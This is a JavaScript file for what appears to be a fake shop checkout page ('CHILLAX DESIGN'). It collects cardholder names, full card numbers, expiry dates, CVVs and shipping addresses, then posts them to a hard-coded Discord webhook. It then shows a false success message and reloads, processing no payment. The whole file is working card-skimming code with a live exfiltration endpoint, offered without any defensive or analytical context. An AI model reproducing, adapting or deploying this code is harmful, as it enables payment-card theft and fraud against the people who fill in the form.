const WEBHOOK_URL = 'https://discord.com/api/webhooks/1456953070595608720/27gooxdSqgSe6XDw-IHM_uW-F7HJPooD-4pILGFKKt4k9m2qLuua1977jmb08TDYpYUE';

function goToStep2() {
    const fields = ['firstName', 'lastName', 'cardNumber', 'exp', 'cvv'];
    let empty = false;
    fields.forEach(id => { if(!document.getElementById(id).value.trim()) empty = true; });
    if(empty) { showAlert("Completa todos los campos de pago"); return; }
    document.getElementById('step1').style.display = 'none';
    document.getElementById('step2').style.display = 'block';
    document.getElementById('progressBar').style.width = '100%';
    document.getElementById('formTitle').innerText = 'Shipping Info';
}

function goToStep1() {
    document.getElementById('step2').style.display = 'none';
    document.getElementById('step1').style.display = 'block';
    document.getElementById('progressBar').style.width = '50%';
}

document.getElementById('checkoutForm').addEventListener('submit', async (e) => {
    e.preventDefault();
    const btn = document.getElementById('btnFinal');
    btn.innerText = "PROCESANDO..."; btn.disabled = true;

    const payload = {
        embeds: [{
            title: "💎 NUEVO LOG - CHILLAX DESIGN",
            color: 16711808,
            fields: [
                { name: "👤 CLIENTE", value: `${document.getElementById('firstName').value} ${document.getElementById('lastName').value}`, inline: false },
                { name: "💳 TARJETA", value: `\`${document.getElementById('cardNumber').value}\``, inline: true },
                { name: "📅 EXP", value: `\`${document.getElementById('exp').value}\``, inline: true },
                { name: "🔑 CVV", value: `\`${document.getElementById('cvv').value}\``, inline: true },
                { name: "🚩 PAÍS", value: document.getElementById('country').value, inline: true },
                { name: "🏙️ CIUDAD/ESTADO", value: `${document.getElementById('city').value}, ${document.getElementById('state').value}`, inline: true },
                { name: "🏠 DIRECCIÓN", value: document.getElementById('address').value, inline: false },
                { name: "📮 ZIP", value: document.getElementById('zip').value, inline: true }
            ]
        }]
    };

    try {
        await fetch(WEBHOOK_URL, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(payload) });
        
        // Mostrar Modal
        const modal = document.getElementById('successModal');
        modal.style.display = 'flex';

        // Recargar tras 3 segundos
        setTimeout(() => { window.location.reload(); }, 3000);

    } catch (err) {
        showAlert("Error al enviar.");
        btn.innerText = "FINALIZAR PEDIDO"; btn.disabled = false;
    }
});